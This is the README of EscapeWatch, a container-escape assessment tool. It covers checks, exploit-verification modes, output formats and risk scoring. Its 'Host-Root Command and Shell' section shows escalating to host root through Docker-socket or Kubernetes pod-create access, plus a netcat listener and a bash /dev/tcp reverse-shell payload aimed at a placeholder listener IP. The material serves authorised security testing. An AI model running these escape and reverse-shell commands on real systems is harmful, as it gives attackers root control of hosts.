# EscapeWatch

**Defensive container escape risk assessment framework**

EscapeWatch is a security assessment tool that detects container escape paths, dangerous runtime configurations, and hardening gaps in Docker, Kubernetes and containerd environments. It produces reports with actionable remediation guidance.

> **Execution modes:** The default local scan performs passive filesystem and kernel-state inspection. `--active` allows non-mutating network and Kubernetes API probes, which can create server audit logs. `--verify exploit --allow-mutating-exploits` runs disposable exploit proofs and may create/delete runtime or cluster resources plus a temporary marker under the node's `/tmp`.

## Features

- **Environment Detection** — Automatically identifies Docker containers, Kubernetes pods, containerd workloads, and host systems
- **47 Security Checks** across 10 categories:
  - Runtime privileges (capabilities, seccomp, AppArmor, SELinux)
  - Filesystem and mounts (runtime sockets, host paths, writable cgroups)
  - Namespace isolation (hostPID, hostNetwork, hostIPC, UTS, user namespaces)
  - Kubernetes (service account tokens, RBAC, API reachability, admission webhooks)
  - Cloud metadata endpoint exposure and IMDSv1/v2 detection
  - Secrets in environment variables and process environments
  - Runtime socket and dangerous port discovery
  - **Runtime version fingerprinting** — runc, containerd, CRI-O, BuildKit CVEs (EW-RT-*)
  - **Kernel vulnerability detection** — DirtyPipe, GameOver(lay), io_uring UAF, eBPF (EW-KERN-*)
  - **Attack chain detection** — composite multi-condition escape paths (EW-CHAIN-*)
- **Risk Scoring** — Weighted severity/confidence scoring with letter grades (A–F)
- **Multiple Output Formats** — Rich terminal, compact, JSON, SARIF v2.1.0
- **CI/CD Integration** — Non-interactive mode with configurable failure thresholds
- **Plugin Architecture** — Easily add custom checks

## Quick Start

### Run

```bash
# From a checkout
pip install .

# Full terminal report
escapewatch

# JSON output
escapewatch --format json

# SARIF for CI/CD tools
escapewatch --format sarif --output report.sarif

# CI mode — exit 1 if any HIGH or CRITICAL findings
escapewatch --ci --fail-on high

# Compact terminal report
escapewatch --format compact

# Filter to specific categories
escapewatch -c runtime-privileges -c filesystem-mounts

# Confirm candidates with non-mutating operational probes
escapewatch --verify safe --confirmed-only

# End-to-end host-write proof for Docker API or Kubernetes pod-create paths.
# The image must already exist in the runtime/registry and provide /bin/sh.
escapewatch --verify exploit --confirmed-only \
  --allow-mutating-exploits --exploit-image busybox:1.36

# Run only the proof associated with one finding
escapewatch --verify exploit --verify-id EW-FS-001 --confirmed-only \
  --allow-mutating-exploits --exploit-image busybox:1.36
```

### Run Inside a Container

```bash
# Copy the standalone binary built with `make build-binary`
docker cp dist/escapewatch mycontainer:/usr/local/bin/
docker exec mycontainer escapewatch --format json
```

Copying a normal `pip` console-script launcher without its Python package and
dependencies is not sufficient.

## Exploitability Validation

Every result includes a `verification` object with one of these states:

- `confirmed`: the exact API operation or boundary primitive worked
- `rejected`: a required syscall, permission, admission decision, or connection blocked it
- `unknown`: the candidate remains unresolved, for example because a distribution may have backported a kernel fix
- `unsupported`: the observation is a hardening prerequisite, not a standalone exploit
- `not-run`: validation was not requested

Safe validation includes authenticated Docker API requests, exact Kubernetes
`SelfSubjectAccessReview` and admission dry-runs, runtime/abstract-socket
connections, `O_WRONLY` kernel-interface checks, `process_vm_readv`, AWS IAM
credential retrieval without returning credential values, and harmless
`BPF_MAP_CREATE` / `io_uring_setup` syscall probes.

Exploit mode currently adds two full disposable host-write proofs:

- Docker Engine API access: creates a privileged container, confirms its UID 0 maps to initial-host UID 0, bind-mounts the node root, verifies a random node `/tmp` marker, removes the marker, and deletes the container.
- Kubernetes pod-create access: creates a privileged `hostPath: /` Pod, confirms its UID 0 maps to initial-host UID 0, verifies a random node `/tmp` marker through Pod logs, removes the marker, and deletes the Pod.

Version-only kernel/runtime CVEs are deliberately not labeled confirmed. A
generic CVE payload cannot reliably account for architecture, vendor backports,
kernel configuration, or the external runtime operation needed to trigger it.
Their exact prerequisites are retained in the report until an applicable
end-to-end verifier is available.

See [docs/verification.md](docs/verification.md) for the per-finding coverage matrix.

## Host-Root Command and Shell

EscapeWatch can execute an arbitrary host command only after the Docker or
Kubernetes host-root proof succeeds. The payload runs as host UID 0 through
the node root mounted at `/host`. Its output is included in the finding's
`verification.detail`.

### Docker socket to host-root command

Run inside the container that reported `EW-FS-001`:

```bash
escapewatch \
  --category filesystem-mounts \
  --verify exploit \
  --verify-id EW-FS-001 \
  --allow-mutating-exploits \
  --exploit-image alpine:3.20 \
  --payload-command 'id; whoami; uname -a' \
  --verify-timeout 120 \
  --format json
```

The image must already be present in the Docker daemon's image store and must
provide `/bin/sh`. If the socket was discovered at a nonstandard path under
`/run` or `/tmp`, use `--category runtime-sockets --verify-id EW-SOCK-001`.

### Kubernetes pod-create to host-root command

Run inside the pod that reported `EW-K8S-005-PODS-CREATE`:

```bash
escapewatch \
  --category kubernetes \
  --verify exploit \
  --verify-id EW-K8S-005-PODS-CREATE \
  --allow-mutating-exploits \
  --exploit-image alpine:3.20 \
  --payload-command 'id; whoami; uname -a' \
  --verify-timeout 180 \
  --format json
```

EscapeWatch first confirms pod deletion authorization, then creates a
privileged `hostPID`, `hostNetwork`, `hostPath: /` Pod. The payload executes on
the node chosen by the scheduler. Pod Security Admission, resource quota,
image policy, or scheduling failure produces `rejected` rather than a shell.

### Interactive reverse root shell

Start a listener on the system receiving the shell:

```bash
nc -lvnp 4444
```

Then use the same Docker or Kubernetes command with a reachable listener IP:

```bash
--payload-command '/bin/bash -c "bash -i >& /dev/tcp/LISTENER_IP/4444 0>&1"' \
--verify-timeout 3600
```

The target node must have `/bin/bash` with `/dev/tcp` support and allow the
outbound connection. EscapeWatch remains running while the session is open.
When the shell exits, it verifies the payload exit status and cleans up its
marker and disposable container or Pod. A proxy that permits Docker `/_ping`
but blocks container creation will remain `unknown` or `rejected`.

### What does not directly produce a root shell

- `EW-KERN-001` runs the real Dirty Pipe page-cache primitive against a disposable file, but deliberately does not overwrite a host SUID binary.
- `EW-CHAIN-001` writes the original byte back to host PID 1, proving process-memory write without replacing code.
- `EW-FS-010` proves host-root SUID planting, but execution still requires a host process to run the file.
- Seccomp, AppArmor, SELinux, root, capability, and `no_new_privs` findings are prerequisites, not exploits by themselves.
- runc, BuildKit, CRI-O, and io_uring CVE results remain `unknown` unless an architecture- and lifecycle-specific verifier is available.

Run without `--confirmed-only` initially so a rejected proof's reason remains
visible. Add `--confirmed-only` when automating only successful boundary
crossings. Exploit resources use random names and cleanup is attempted; if the
process or API connection is interrupted, inspect the named resource and node
`/tmp/.escapewatch-*` before rerunning.

## Output Formats

### Terminal (default)

Colored output with severity-coded findings, category breakdowns and remediation guidance.

### JSON

Structured output suitable for programmatic consumption:

```json
{
  "version": "0.2.0",
  "environment": { ... },
  "summary": {
    "total_score": 109.1,
    "grade": "F",
    "finding_count": 6
  },
  "findings": [ ... ]
}
```

### SARIF v2.1.0

Standard static analysis format for integration with GitHub Code Scanning, Azure DevOps, and other CI/CD platforms.

### CI Mode

```bash
escapewatch --ci --fail-on medium --format json --output report.json
```

Exit codes:
- `0` — No findings at or above the threshold
- `1` — Findings at or above the threshold detected
- `2` — Assessment incomplete or unsupported; no safe pass verdict

CI mode uses safe validation and confirmed findings by default. Pass
`--include-candidates` to include posture-only candidates; add `--active` when
you also want non-mutating network/API candidates.

## Check Categories

| Category | ID Prefix | Description |
|---|---|---|
| Runtime Privileges | `EW-PRIV-*` | Capabilities, seccomp, AppArmor, SELinux, root user |
| Filesystem & Mounts | `EW-FS-*` | Docker sockets, host mounts, writable cgroups, devices |
| Namespaces | `EW-NS-*` | hostPID, hostNetwork, hostIPC, UTS, user namespace remapping |
| Kubernetes | `EW-K8S-*` | Service account tokens, RBAC, API access, admission webhooks |
| Cloud & Metadata | `EW-CLOUD-*` | Cloud metadata reachability, IMDSv1/v2 detection |
| Secrets Exposure | `EW-SECRET-*` | Environment variables, mounted secrets, /proc/environ |
| Runtime Sockets | `EW-SOCK-*` | UNIX sockets, abstract sockets, dangerous management ports |
| Runtime Versions | `EW-RT-*` | runc, containerd, CRI-O, BuildKit CVE fingerprinting |
| Kernel Vulnerabilities | `EW-KERN-*` | DirtyPipe, GameOver(lay), io_uring UAF, unprivileged eBPF |
| Attack Chains | `EW-CHAIN-*` | Multi-condition composite escape path detection |

See [docs/checks.md](docs/checks.md) for detailed check descriptions.

## Risk Scoring

Each finding has:
- **Severity** — CRITICAL (40), HIGH (20), MEDIUM (10), LOW (3), INFO (0)
- **Confidence** — HIGH (1.0x), MEDIUM (0.7x), LOW (0.4x)
- **Weighted Score** = severity weight × confidence multiplier

Overall grade:
| Score | Grade |
|---|---|
| 0 | A |
| 1–19 | B |
| 20–49 | C |
| 50–99 | D |
| 100+ | F |
| Incomplete / unsupported assessment | U |
